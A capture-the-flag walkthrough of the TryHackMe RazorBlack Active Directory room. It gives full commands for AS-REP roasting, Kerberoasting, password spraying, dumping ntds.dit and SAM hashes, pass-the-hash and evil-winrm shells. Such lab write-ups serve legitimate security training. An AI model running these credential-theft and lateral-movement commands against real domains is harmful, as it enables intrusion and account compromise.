# RazorBlack TryHackMe Walkthrough

## Attack Flow
Here is the attack chain broken down into simple, step-by-step actions:



## Overview
RazorBlack is a medium Active Directory room on TryHackMe. It focuses on enumeration, credential hunting, lateral movement, and privilege escalation to fully compromise the domain.

**Skills covered:** AD Enumeration, AS-REP Roasting, Kerberoasting, Credential Dumping, Pass-the-Hash, Windows Privilege Escalation, SeBackupPrivilege Exploitation, Domain Controller Compromise.

---

## 1. Initial Enumeration
A port scan showed typical Domain Controller ports open: 53 (DNS), 80 (HTTP), 88 (Kerberos), 135 (RPC), 139/445 (SMB), 389 (LDAP), 3389 (RDP). The open Kerberos port confirmed this was a Domain Controller.

![[Pasted image 20261209150720.png|378]]

## 2. Initial Access via NFS
Port 2049 ran NFS, which is like SMB for file sharing and was an easy entry point. First the available shares were listed,
 ```
 showmount -e 10.49.182.165
 ```
**Note**: **`-e`** stands for **exports**. It queries an NFS server.`showmount -e` may return empty or fail on servers configured strictly for NFSv4.

Then a folder was created to mount the share, and the share was mounted using root (mounting requires root privileges).

```
mkdir mnt
mount 10.49.182.165:/users mnt
ls -la mnt
```

![[Pasted image 20261209150754.png|547]]

Two interesting files turned up: `employee_status.xlsx` and `sbradley.txt`. The txt file held the first flag.

![[Pasted image 20261209150819.png|450]]

 and the spreadsheet listed employee names and roles.
![[Pasted image 20261209150846.png|587]]

## 3. Username Pattern Identification
One file was named after "Steven Bradley," which revealed the username format: first initial + last name. Using the names from the spreadsheet, a username list was built.

```
dport
iroyce 
tvidal 
aedwards
cingram 
ncassidy
rzaydan 
lvetrova 
rdelgado 
twilliams 
sbradley 
clin
```

## 4. AS-REP Roasting Attack
With valid usernames in hand, the next step was checking for AS-REP roasting — 
>**this targets accounts that skip Kerberos pre-authentication, letting an attacker pull their encrypted data and crack it offline. The hashes were requested with impacket, then cracked with hashcat.**

```
impacket-GetNPUsers -usersfile users.txt -request -format hashcat -outputfile ASREProastables.txt razorblack.thm/ -dc-ip 10.49.182.165
```

![[Pasted image 20261209150944.png|700]]

```
hashcat -a 0 -m 18200 ASREProastables.txt /usr/share/wordlists/rockyou.txt
```

>Cracking with hashcat
![[Pasted image 20261209151032.png]]

**Result**: **twilliams : roastpotatoes**

## 5. Credential Reuse and Password Reset Abuse
The recovered password was tested against every user to check for reuse.

```
nxc smb 10.49.182.165 -u users.txt -p roastpotatoes --continue-on-success
```
>This command runs **NetExec (`nxc`)** using the **SMB** protocol to spray a single password (`roastpotatoes`) against every username in `users.txt` on target `10.49.182.165`, without stopping after the first valid login.
![[Pasted image 20261209151121.png]]

User `sbradley` showed as requiring a password change, meaning the password was correct but expired. Since impacket can perform password resets with valid (expired) credentials, the password was reset directly.

```
impacket-changepasswd raz0rblack.thm/sbradley:roastpotatoes@10.49.185.95 -newpass tomato@123
```
>

![[Pasted image 20261209151144.png]]

## 6. SMB Enumeration (as sbradley)
With the new password, shares were re-enumerated, revealing a new accessible share called `trash`.

```
nxc smb 10.49.185.95 -u sbradley -p tomato@123 --shares
```

![[Pasted image 20261209151216.png]]

## 7. Looting the Trash Share
Connecting to the share and downloading its contents turned up a flag, a chat log, and a password-protected zip file.

```
smbclient //10.49.182.165/trash -U sbradley
get sbradley.txt
get experiment_gone_wrong.zip
get chat_log_20210222143423.txt
```

***`Trash share file listing`***

![[Pasted image 20261209151319.png]]

`~~sbradley.txt flag and chat log contents~~`

![[Pasted image 20261209151512.png]]

The chat log mentioned a CVE being exploited, but attempts to reproduce that exploit didn't work, so focus shifted to the zip file instead.

## 8. Cracking the Zip Password
The zip's password hash was extracted and cracked offline.

```
zip2john experiment_gone_wrong.zip > zip_hash.txt
```

```
john --wordlist=/usr/share/wordlists/rockyou.txt zip_hash.txt
```

![[Pasted image 20261209151601.png]]

Result: **electromagnetismo**

## 9. Dumping Domain Hashes from the Zip
Inside the zip were `ntds.dit` and `system.hive` — files that hold the entire domain's password hashes. These were extracted and dumped.

```
unzip experiment_gone_wrong.zip
```

```
impacket-secretsdump LOCAL -ntds ntds.dit -system system.hive | tee hash_dump.txt
cat hash_dump.txt | cut -d ":" -f 4 | tee final_hash.txt
```


>**Note**:
> - **`impacket-secretsdump LOCAL`**: Runs Impacket's `secretsdump` locally without connecting to a live target over the network.
  >  
> - **`-ntds ntds.dit -system system.hive`**: Provides the Active Directory database (`ntds.dit`) and registry hive (`system.hive`) needed to decrypt stored secrets.
  >  
> - **`| tee hash_dump.txt`**: Prints the output to your terminal while simultaneously writing it to `hash_dump.txt`.
![[Pasted image 20261209151716.png]]

Extracted all domain user hashes.

The hash list was cleaned up by removing lines at the top and bottom that weren't actual hash entries.
```
cat hash_dump.txt | cut -d ":" -f 4 | tee final_hash.txt
```
>This pipeline reads `hash_dump.txt`, extracts the **4th colon-separated field** from every line, and writes the result to both your terminal and `final_hash.txt`.

![[Pasted image 20261209151852.png]]


## 10. Pass-the-Hash Spray
The cleaned hash list was sprayed against all known usernames to find a working hash.

```
nxc smb 10.48.178.141 -u users.txt -H final_hash.txt --continue-on-success
```

![[Pasted image 20261209152119.png]]

Result: **lvetrova : f220d3988deb3f516c73f40ee16c431d**

This user had a flag stored inside an encrypted XML credential file in their home directory, which was extracted with PowerShell.

```
$credential = Import-Clixml -Path lvetrova.xml
$credential.GetNetworkCredential().password
```
#### Line-by-Line Breakdown:
>
>- **`$credential = Import-Clixml -Path lvetrova.xml`**: Reads lvetrova.xml file created with `Export-Clixml` and reconstructs the saved PowerShell object (commonly a `PSCredential` containing a username and a `SecureString` password).
  >  
>- **`$credential.GetNetworkCredential().password`**: Converts the `SecureString` inside `$credential` into a `System.Net.NetworkCredential` object and accesses its `.Password` property as plain text.


![[Pasted image 20261209152213.png|527]]

## 11. Kerberoasting Attack
Using lvetrova's access, 
>**Service accounts were targeted for Kerberoasting — requesting service tickets that can be cracked offline to recover a service account's plaintext password.**

```
impacket-GetUserSPNs raz0rblack.thm/lvetrova -hashes <hash> -dc-ip 10.49.182.165 -request
```
>An **SPN (Service Principal Name)** links a network service (like a web server or database) to a specific account in Active Directory so users can log into it with Kerberos.
>
>- If an SPN is on a normal **user account**, any logged-in user can ask Kerberos for a service ticket for it.
>
>- That ticket has a piece encrypted with that user's password, so an attacker can save it and try to guess the password offline (**Kerberoasting**).

![[Pasted image 20261209160214.png|700]]


```
hashcat -a 0 -m 13100 krb_hash.txt /usr/share/wordlists/rockyou.txt
```

![[Pasted image 20261209160259.png]]

Result: **xyan1d3 : cyanide9amine5628**

## 12. Remote Access via WinRM
These credentials worked for WinRM, giving a full shell.

```
evil-winrm -i 10.49.161.100 -u xyan1d3 -p cyanide9amine5628
whoami /all
```
>**Evil-WinRM** is a Ruby-based command-line tool used in penetration testing to get an interactive PowerShell shell on a Windows machine over **WinRM** (Windows Remote Management).
![[Pasted image 20261209160315.png]]

Checking privileges showed this user had **SeBackupPrivilege** enabled, which is a known privilege escalation path since it allows reading any file regardless of permissions, including protected system files.

## 13. Exploiting SeBackupPrivilege
The privilege was abused to back up and download the SAM and SYSTEM registry hives, which hold local account password hashes.

```
reg save hklm\sam C:\Users\xyan1d3\Documents\sam
reg save hklm\system C:\Users\xyan1d3\Documents\system
download sam
download system
```
>- **`SAM` (Security Account Manager):** Stores local account metadata and password hashes on that host.**`SYSTEM`:** Holds the encryption keys (`Syskey`) used to protect secrets in the `SAM` hive. While - **`ntds.dit`:** The main Active Directory database file containing directory objects, password hashes, and Kerberos secrets.**`SYSTEM`:** Holds the `Syskey` needed to unlock the encrypted secrets inside `ntds.dit`.

![[Pasted image 20261209160338.png]]

These were dumped locally to recover the local Administrator hash.

```
impacket-secretsdump LOCAL -sam sam -system system
```

![[Pasted image 20261209160635.png]]

## 14. Full Domain Compromise
The recovered Administrator hash was used directly for a Pass-the-Hash login via WinRM, giving full Domain Controller access.

```
evil-winrm -i 10.49.132.214 -u administrator -H 9689931bed40ca5a2ce1218210177f0c
```

![[Pasted image 20261209160717.png]]

---

## Conclusion
This machine showed how several small misconfigurations chain together into full domain compromise: anonymous NFS access, AS-REP roastable accounts, password reuse, improperly secured domain backups, and excessive user privileges. Together these led to full Domain Administrator access, closely mirroring real-world AD penetration testing engagements.
